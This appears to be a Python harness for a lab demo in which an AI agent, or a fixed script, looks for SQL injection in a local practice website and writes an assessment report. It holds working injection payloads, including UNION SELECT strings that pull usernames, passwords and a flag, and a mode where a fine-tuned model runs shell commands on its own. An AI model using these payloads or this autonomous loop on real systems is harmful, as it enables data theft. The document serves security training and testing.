"""
agent_loop.py
-------------
The HARNESS: runs the agent in a loop. It asks the "brain" what to do, performs
the action, checks the result for signs of SQL injection, decides when to stop,
and writes a report.

Two brains (set BRAIN in config.py):
  - "script": a fixed list of demo payloads sent to the search box. No AI needed,
    always works. Good for a quick, reliable demo.
  - "model": the fine-tuned AI model decides each step itself and issues real
    shell commands, which the safe executor runs. Needs the model to be served
    (see config.MODEL_API_URL).

Run it (the practice website must be running first):
    ./.venv/Scripts/python.exe agent/agent_loop.py
"""

import os
import sys
import time
import datetime
from urllib.parse import urlparse

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import config
import analyzer
import executor
import model_brain

import requests


def safety_check(url):
    host = urlparse(url).hostname
    if host not in config.ALLOWED_HOSTS:
        raise SystemExit(
            f"REFUSED: '{host}' is not an allowed target. Allowed: {sorted(config.ALLOWED_HOSTS)}"
        )


# ---------------------------------------------------------------------------
# SCRIPT BRAIN (no AI): a fixed plan of (thought, payload) pairs.
# ---------------------------------------------------------------------------
PLAN = [
    ("First do a normal search, to see how the page behaves normally.", "Laptop"),
    ("Add a single quote to see if it breaks the SQL query.", "'"),
    ("Try an always-true condition to change the query's logic.", "' OR '1'='1"),
    ("Use a UNION to pull the hidden users table through the search box.",
     "' UNION SELECT id, username, password, role FROM users -- "),
    ("Use a UNION to steal the secret flag from the flags table.",
     "' UNION SELECT id, flag, flag, id FROM flags -- "),
]


def run_script_mode():
    """Send fixed payloads to the search box over HTTP."""
    print("Brain: SCRIPT (fixed demo payloads)\n")
    history, evidence, start, confirmed = [], [], time.time(), False

    for step in range(min(config.MAX_STEPS, len(PLAN))):
        if time.time() - start > config.TIME_LIMIT_SECONDS:
            print("Stopping: time limit reached.")
            break
        thought, payload = PLAN[step]
        print(f"--- Step {step + 1} ---\nThought: {thought}\nTrying : {payload!r}")

        url = config.TARGET_URL + config.SEARCH_PATH
        observation = requests.get(url, params={config.SEARCH_PARAM: payload}, timeout=10).text

        err = analyzer.looks_like_sql_error(observation)
        flag = analyzer.contains_flag(observation)
        history.append({"command": f"search q={payload!r}", "observation": "(web response)",
                        "error": err, "flag": flag})
        confirmed = _report_step(err, flag, payload, evidence) or confirmed
        print()
        if flag:
            print("Goal reached: injection confirmed and secret data extracted.\n")
            break

    write_report(confirmed, evidence, history, start)


def run_model_mode():
    """Let the fine-tuned model choose real shell commands; the executor runs them."""
    print("Brain: MODEL (the fine-tuned AI chooses the commands)\n")
    goal = (
        f"Find and confirm a SQL injection in the web app at {config.TARGET_URL}. "
        f"Begin by exploring the site. The product search page is "
        f"{config.SEARCH_PATH} with a parameter named '{config.SEARCH_PARAM}'."
    )
    history, evidence, start, confirmed = [], [], time.time(), False
    empty_replies, MAX_EMPTY = 0, 3   # retry if the model forgets to give a command

    for step in range(config.MAX_STEPS):
        if time.time() - start > config.TIME_LIMIT_SECONDS:
            print("Stopping: time limit reached.")
            break
        try:
            thought, command = model_brain.choose_next(goal, history)
        except Exception as e:  # noqa: BLE001
            # The local model server can throw a transient 500. Retry once after a
            # short pause before giving up on the whole run.
            print(f"  (model call failed: {e} -- retrying once in 3s)")
            time.sleep(3)
            try:
                thought, command = model_brain.choose_next(goal, history)
            except Exception as e2:  # noqa: BLE001
                print(f"Stopping: could not reach the model at {config.MODEL_API_URL}\n  ({e2})")
                break
        if not command:
            # Instead of giving up, nudge the model to try again (up to MAX_EMPTY).
            empty_replies += 1
            print(f"--- Step {step + 1} ---\nThought: {thought or '(none)'}\n(no command returned)")
            if empty_replies >= MAX_EMPTY:
                print("Stopping: the model gave no command after several nudges.")
                break
            history.append({
                "thought": thought or "(none)", "command": "(none)",
                "observation": ("You did not give a Command. Reply with exactly two "
                                "lines:\nThought: <reasoning>\nCommand: <one shell command>"),
                "error": None, "flag": None, "nudge": True,
            })
            print("  -> nudging the model to output a valid command.\n")
            continue

        empty_replies = 0   # a real command arrived; reset the counter
        print(f"--- Step {step + 1} ---\nThought: {thought}\nCommand: {command}")
        if command.strip().lower() == "done":
            print("The model signalled it is done.\n")
            break

        observation = executor.run_command(command)   # full (up to MAX_CAPTURE_CHARS)
        short = observation if len(observation) < 300 else observation[:300] + " ..."
        print(f"Observation: {short}")

        # Scan the FULL response: the leaked DB error / extracted flag often sits
        # low in the page, below a large CSS header.
        err = analyzer.looks_like_sql_error(observation)
        flag = analyzer.contains_flag(observation)
        # Feed the small model only a trimmed copy, so its context stays coherent.
        model_obs = observation[: config.MAX_OBSERVATION_CHARS]
        history.append({"thought": thought, "command": command, "observation": model_obs,
                        "error": err, "flag": flag})
        confirmed = _report_step(err, flag, command, evidence) or confirmed
        print()
        if flag:
            print("Goal reached: injection confirmed and secret data extracted.\n")
            break

    write_report(confirmed, evidence, history, start)


def _report_step(err, flag, what, evidence):
    """Print and record evidence for one step. Returns True if something confirmed."""
    confirmed = False
    if err:
        print(f"  -> Database error leaked ('{err}') = the site is INJECTABLE.")
        evidence.append(f"- `{what}` caused a database error (`{err}`). This confirms SQL injection.")
        confirmed = True
    if flag:
        print(f"  -> Extracted secret data: {flag}")
        evidence.append(f"- `{what}` extracted secret data: `{flag}`.")
        confirmed = True
    if not err and not flag:
        print("  -> no obvious sign of injection.")
    return confirmed


def write_report(confirmed, evidence, history, start):
    duration = round(time.time() - start, 1)
    now = datetime.date.today().isoformat()
    # Nudge turns (where we asked the model to retry) are bookkeeping, not real
    # attack steps, so leave them out of the report.
    steps = [h for h in history if not h.get("nudge")]
    lines = [
        "# SQL Injection Assessment Report", "",
        f"- **Target:** {config.TARGET_URL}",
        f"- **Brain:** {config.BRAIN}",
        f"- **Date:** {now}",
        f"- **Steps taken:** {len(steps)}",
        f"- **Time taken:** {duration} seconds",
        f"- **Result:** {'VULNERABLE to SQL injection' if confirmed else 'No SQL injection confirmed'}",
        "", "## Evidence",
    ]
    lines += evidence if evidence else ["- None found within the step/time limit."]
    lines += ["", "## Every step the agent took", "",
              "| # | command / payload | db error? | secret? |", "|---|---|---|---|"]
    for i, h in enumerate(steps, 1):
        cmd = str(h.get("command", "")).replace("|", "\\|")
        err = h.get("error") or "-"
        flag = h.get("flag") or "-"
        lines.append(f"| {i} | `{cmd}` | {err} | {flag} |")
    lines.append("")

    os.makedirs(os.path.dirname(config.REPORT_PATH), exist_ok=True)
    with open(config.REPORT_PATH, "w", encoding="utf-8") as f:
        f.write("\n".join(lines) + "\n")
    print(f"Report written to: {config.REPORT_PATH}")


def main():
    safety_check(config.TARGET_URL)
    print(f"Target: {config.TARGET_URL}  (localhost only)")
    print(f"Limits: at most {config.MAX_STEPS} steps or {config.TIME_LIMIT_SECONDS}s")
    if config.BRAIN == "model":
        run_model_mode()
    else:
        run_script_mode()


if __name__ == "__main__":
    main()
